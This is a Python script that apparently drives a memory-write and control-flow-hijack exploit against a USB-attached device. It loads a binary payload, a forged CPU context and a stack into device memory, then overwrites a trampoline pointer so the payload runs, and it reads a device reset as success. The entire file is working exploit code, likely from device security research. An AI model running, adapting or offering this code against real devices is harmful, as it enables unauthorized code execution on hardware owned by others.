#!/usr/bin/env python3
"""Run ONE lunprobe payload (single session), reset.  Diagnostic-focused."""
import argparse
import struct
import sys
import time

sys.path.insert(0, __import__("os").path.dirname(__import__("os").path.abspath(__file__)))
import m35_exec as m

TABLE_ADDR = 0xC5200000


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--lun", type=lambda x: int(x, 0), required=True)
    ap.add_argument("--sector", type=lambda x: int(x, 0), required=True)
    ap.add_argument("--mode", type=lambda x: int(x, 0), required=True)
    a = ap.parse_args()

    s = m.open_session(False)
    s.scratch = s.part(b"UL_KEYS")
    s.invoke = s.scratch
    print(f"[ok] scratch dev={s.scratch[0]} id={s.scratch[1]}", flush=True)

    tbl = struct.pack("<III", a.lun, a.sector, a.mode)
    payload = open("payload_lunprobe.bin", "rb").read()
    print(f"[runner] payload {len(payload)} bytes, table "
          f"lun={a.lun} sector={a.sector:#x} mode={a.mode}", flush=True)

    loader_addr = 0xE0001000
    ctx_addr = 0xE0000000
    stack_addr = 0xE0100000
    ctx = bytearray(0x110)
    for off, val in ((0xF0, loader_addr), (0xF8, stack_addr),
                     (0x100, m.MMU_DISABLE), (0x108, m.SPSR_EL1H_MASKED)):
        struct.pack_into("<Q", ctx, off, val)
    stack = struct.pack("<QQQQ", 0, m.RESET_STUB, 0, 0)

    s.enter_compressed()
    cur = 0
    cur = s.write_mem(cur, TABLE_ADDR, tbl)
    cur = s.write_mem(cur, ctx_addr, bytes(ctx))
    cur = s.write_mem(cur, loader_addr, payload)
    cur = s.write_mem(cur, stack_addr, stack)
    s.write_mem(cur, m.REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
    s.reset_cursor()
    print("[runner] arm hook1", flush=True)
    try:
        s.write_mem(0, m.TX_TRAMPOLINE, struct.pack("<Q", m.CONTEXT_RESTORE))
    except (m.usb.core.USBError, RuntimeError) as e:
        print(f"[runner] arming ended: {type(e).__name__}", flush=True)
    time.sleep(2)
    try:
        s.cmd(101, 9, timeout=5000)
    except (m.usb.core.USBError, RuntimeError):
        pass
    time.sleep(10)
    try:
        s.cmd(100, 0, timeout=5000)
        print("[runner] device STILL ANSWERING -> chain did not take", flush=True)
        return 1
    except (m.usb.core.USBError, RuntimeError):
        print("[runner] device reset -> payload executed", flush=True)
        return 0


if __name__ == "__main__":
    sys.exit(main())
